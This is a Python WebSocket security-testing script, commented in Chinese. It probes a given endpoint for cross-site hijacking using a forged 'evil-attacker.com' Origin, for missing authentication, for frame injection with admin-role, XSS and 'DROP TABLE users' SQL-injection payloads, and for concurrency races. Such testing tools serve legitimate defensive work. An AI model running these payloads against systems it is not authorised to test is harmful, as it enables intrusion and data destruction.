#!/usr/bin/env python3
"""websocket_test.py — WebSocket 安全测试（yueluo-boost）
测试: CSWSH(跨站WS劫持) / 每消息授权缺失 / WS帧注入 / 并发竞态
用法: python3 websocket_test.py <ws-url> [--origin <origin>] [--token <auth-token>]"""
import sys, json, time, threading
sys.stdout.reconfigure(encoding='utf-8')
try:
    import websocket
except ImportError:
    print('[ERR] pip install websocket-client'); sys.exit(1)

import argparse
p = argparse.ArgumentParser()
p.add_argument('url', help='ws:// 或 wss:// URL')
p.add_argument('--origin', help='Origin 头（CSWSH 测试用）')
p.add_argument('--token', help='认证 token')
p.add_argument('--msg', help='测试消息（JSON格式）', default='{"action":"test"}')
p.add_argument('--count', type=int, default=5, help='消息发送次数')
args = p.parse_args()

def ws_connect(origin=None, token=None):
    hdr = []
    if origin: hdr.append(f'Origin: {origin}')
    if token: hdr.append(f'Authorization: Bearer {token}')
    return websocket.create_connection(args.url, header=hdr, timeout=10)

print('=== [1] CSWSH 跨站 WebSocket 劫持测试 ===')
try:
    ws_no_origin = ws_connect()
    print('[INFO] 无 Origin 头连接成功 → 可能缺少 Origin 校验')
    ws_no_origin.close()
except Exception as e:
    print(f'[INFO] 无 Origin 连接: {str(e)[:80]}')

try:
    ws_evil = ws_connect(origin='https://evil-attacker.com')
    print('[CRITICAL] 恶意 Origin 连接成功 = CSWSH 确认!')
    ws_evil.close()
except Exception as e:
    print(f'[OK] 恶意 Origin 被拒绝: {str(e)[:80]}')

print('\n=== [2] 无认证连接测试 ===')
try:
    ws_noauth = websocket.create_connection(args.url, timeout=10)
    print('[HIGH] 无认证连接成功!')
    ws_noauth.close()
except Exception as e:
    print(f'[OK] 无认证被拒绝: {str(e)[:80]}')

print('\n=== [3] WS 帧注入测试 ===')
try:
    ws = ws_connect()
    payloads = [
        json.dumps({"action": "admin", "role": "admin"}),
        json.dumps({"action": "sendMessage", "userId": "other_user"}),
        '{"<script>alert(1)</script>"}',
        "'; DROP TABLE users; --",
    ]
    for i, pl in enumerate(payloads):
        ws.send(pl)
        try:
            ws.settimeout(3)
            resp = ws.recv()
            print(f'  [{i+1}] 发送: {pl[:50]} → 回复: {resp[:100]}')
        except:
            print(f'  [{i+1}] 发送: {pl[:50]} → 无回复')
    ws.close()
except Exception as e:
    print(f'[ERR] {str(e)[:80]}')

print('\n=== [4] 并发消息竞态 ===')
results = []
lock = threading.Lock()
def ws_race(idx):
    try:
        ws = ws_connect()
        ws.send(args.msg)
        ws.settimeout(3)
        try:
            r = ws.recv()
            with lock:
                results.append((idx, r[:100]))
        except:
            pass
        ws.close()
    except:
        pass
threads = [threading.Thread(target=ws_race, args=(i,)) for i in range(5)]
for t in threads: t.start()
for t in threads: t.join()
print(f'并发响应数: {len(results)}/5')
for idx, r in results:
    print(f'  [{idx}] {r}')
